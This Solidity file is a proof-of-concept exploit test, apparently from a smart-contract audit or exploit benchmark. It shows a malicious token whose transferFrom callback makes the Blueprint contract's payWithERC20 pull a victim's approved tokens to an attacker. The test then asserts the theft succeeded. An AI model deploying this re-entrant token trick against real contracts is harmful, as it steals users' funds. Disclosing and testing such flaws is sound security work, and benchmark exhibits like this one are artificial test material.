// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprintPay_225_L05_r2 {
    function payWithERC20(address erc20TokenAddress, uint256 amount, address fromAddress, address toAddress) external;
}

contract MaliciousToken_225_L05_r2 {
    address public blueprint;
    address public token;
    address public victim;
    address public attacker;
    uint256 public amount;
    bool public triggered;

    constructor(address _blueprint, address _token, address _victim, address _attacker, uint256 _amount) {
        blueprint = _blueprint;
        token = _token;
        victim = _victim;
        attacker = _attacker;
        amount = _amount;
    }

    function transferFrom(address, address, uint256) external returns (bool) {
        if (!triggered) {
            triggered = true;
            IBlueprintPay_225_L05_r2(blueprint).payWithERC20(token, amount, victim, attacker);
        }
        return true;
    }
}

contract Exploit_225_L05_r2 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xA11CE);
        address attacker = address(0xB0B);
        uint256 stealAmount = 1000;

        MaliciousToken_225_L05_r2 malToken =
            new MaliciousToken_225_L05_r2(address(blueprint), address(mockToken), victim, attacker, stealAmount);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);
        blueprint.addPaymentAddress(address(malToken));
        blueprint.setCreateAgentTokenCost(address(malToken), 1);

        mockToken.mint(victim, stealAmount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), stealAmount);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        bytes32 pid = bytes32(uint256(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980));
        string memory base64Proposal = "proposal";
        string memory serverURL = "server";
        (bytes memory sig,) = generateSignature(pid, base64Proposal, serverURL);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            pid, base64Proposal, attacker, serverURL, address(malToken), sig
        );

        assertEq(mockToken.balanceOf(victim), 0, "victim did not lose funds");
        assertEq(mockToken.balanceOf(attacker), stealAmount, "attacker did not gain funds");
    }
}
